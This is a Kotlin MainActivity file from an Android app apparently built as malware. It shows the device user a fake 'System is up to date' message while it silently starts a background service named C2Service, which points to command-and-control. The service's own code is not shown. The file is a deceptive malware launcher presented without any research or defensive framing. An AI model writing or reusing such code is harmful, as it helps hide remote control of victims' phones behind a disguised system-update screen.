// android/app/src/main/java/com/dark/deviceinfo/MainActivity.kt
package com.dark.deviceinfo

import android.app.Activity
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.view.Gravity
import android.widget.LinearLayout
import android.widget.TextView

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.gravity = Gravity.CENTER
        
        val text = TextView(this)
        text.text = "System is up to date.\nVersion 14.2.1"
        text.textSize = 18f
        layout.addView(text)
        setContentView(layout)

        val intent = Intent(this, C2Service::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }
}
